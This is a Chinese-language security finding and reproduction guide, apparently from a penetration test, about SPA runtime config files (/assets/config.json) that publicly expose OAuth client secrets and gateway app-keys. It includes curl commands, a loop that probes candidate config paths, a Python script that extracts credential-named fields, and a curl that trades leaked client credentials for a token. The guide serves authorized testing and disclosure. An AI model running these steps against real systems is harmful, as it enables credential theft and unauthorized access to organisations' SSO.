# SPA 公开 /assets/config.json 明文下发 RHSSO OAuth client_secret 与 legacy 网关 app-key

## 结论
SPA 的运行时配置文件 `/<APP_BASE>/assets/config.json` 匿名可读（200 / application/json），
里面不仅有 API 基址，还明文躺着 **OAuth2 客户端密钥**与**legacy 网关键**：
`system_code`、`clientId` / `clientSecret`（external + internal 两套）、
`authenticationSsoTicket`（`/auth/oauth/v1/token`）、`/cryptographic_security/v1/keys` 端点，
以及旧网关的 `gw-app-key`。同批文件还常带内部 corp 主机名（ESB / SSO HUB 环境）。
等于把生产 SSO 的客户端凭据与票据签发端点交给任何公网访问者。

> 入库时所有 clientId / clientSecret / app-key 已脱敏为 `<REDACTED>`；复现时现拉现用，不要照抄旧值。

## 前置条件
- 目标为 SPA 前端（Angular/React/Vue 均可），静态资源目录直接可访问。
- 零账号、零 Cookie、零 Authorization。
- 本机挂系统代理时 `--noproxy '*'`；否则代理页可能造成假 200。

## 复现步骤

### 1) 直接取配置
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -D - \
  -o cfg.json \
  https://<HOST>/assets/config.json
```
判据：`200` + `content-type: application/json` + body 可 json 解析，且至少出现
`system_code` / `clientId` / `clientSecret` / `appKey` 里的两个。

### 2) 按候选路径批量找（不同脚手架放的位置不同）
```bash
for p in assets/config.json assets/config/config.json assets/env.json \
         assets/environment-specific-settings/settings.json config.json \
         assets/app-config.json assets/config/config.prod.json; do
  printf '%-55s ' "$p"
  curl -sk --noproxy '*' -A 'okhttp/4.12.0' -o /tmp/c.json \
    -w '%{http_code} %{size_download} %{content_type}\n' \
    "https://<HOST>/<APP_BASE>/$p"
done
```
`<APP_BASE>` 是 SPA 部署前缀（`/`、`/app/`、`/obi/<module>/` 等）；找不到时从前端
`index.html` 引用的 JS bundle 里 `grep -o 'assets/[a-z./-]*config[^"'"'"']*'`。

### 3) 结构化提取
```python
import json
d = json.load(open("cfg.json"))
HINT = ("secret","key","token","clientid","client_id","appkey","password","passwd")
def walk(o, p=""):
    if isinstance(o, dict):
        for k, v in o.items(): walk(v, p + "/" + k)
    elif isinstance(o, list):
        for i, v in enumerate(o): walk(v, f"{p}[{i}]")
    else:
        if any(t in p.lower() for t in HINT):
            print(p, "=", str(o)[:100])
walk(d)
```

### 4) 判据（三条同时成立）
1. 匿名 GET 200 且 content-type 是 JSON（不是 SPA 的 index.html 回退）；
2. 解析出的 JSON 里存在 `clientSecret` / `clientId` / `appKey` 这类**凭据语义**字段，值非空非占位；
3. **同族对照**：同公司其他 SPA 的同类 config.json 若只含 `system_code` + `appKey` 而无 `clientSecret`，
   说明本实例确实多泄了一层 —— 既用于定级，也避免把「本来就公开的前端配置」误报成漏洞。

## 后续验证（有授权边界）
`clientId/clientSecret` 属于哪类 OAuth2 客户端、能走哪种 grant，取决于 `authenticationSsoTicket`
指向的 token 端点：
```bash
curl -sk --noproxy '*' -X POST 'https://<SSO_HOST>/auth/oauth/v1/token' \
  -d 'grant_type=client_credentials&client_id=<REDACTED>&client_secret=<REDACTED>&scope=openid'
```
- `200` + `access_token`：客户端凭据有效（**只在本靶标授权范围内使用**，不要拿去打第三方组织）。
- `401 invalid_client`：可能已轮换，或该 client 只允许 `authorization_code` + 白名单 redirect_uri。
- `400 unsupported_grant_type`：该客户端仅限浏览器 flow，凭据价值降为「可伪造 authorize 请求」。

`gw-app-key` 是 legacy 网关头，按目标前端代码里实际使用的头名试：
`apikey` / `X-APP-KEY` / `appKey` / `x-gw-app-key`。

## 失败 / 误判排查
| 现象 | 原因与处置 |
|---|---|
| 200 但返回 HTML | SPA history 回退，不是配置文件；看 content-type 与能否 JSON 解析 |
| 404 | 前缀/文件名猜错；从 index.html 引用的 JS bundle 里 grep `config.json` / `assets/` 找真实路径 |
| JSON 里凭据是空串/占位符 | 该环境用服务端注入，不构成泄露 |
| 假 200 | 本机代理未 `--noproxy '*'` |
| 静态资源 403 | CDN 只放行了 Referer/UA，补 `-A` 与 `-e https://<HOST>/` |

## 影响与边界
- 凭据明文公开 → 可尝试换取 OAuth token、研究票据伪造链；实际可利用性取决于 token 端点的 grant 与 scope。
- 内部 corp 主机名（ESB / SSO HUB）只作拓扑情报；第三方只打其暴露的那个接口，不要扩散到其整个组织。
- 该文件常被 CDN 长缓存：轮换凭据不会立刻从公网消失，取证可留证但不要长期复用。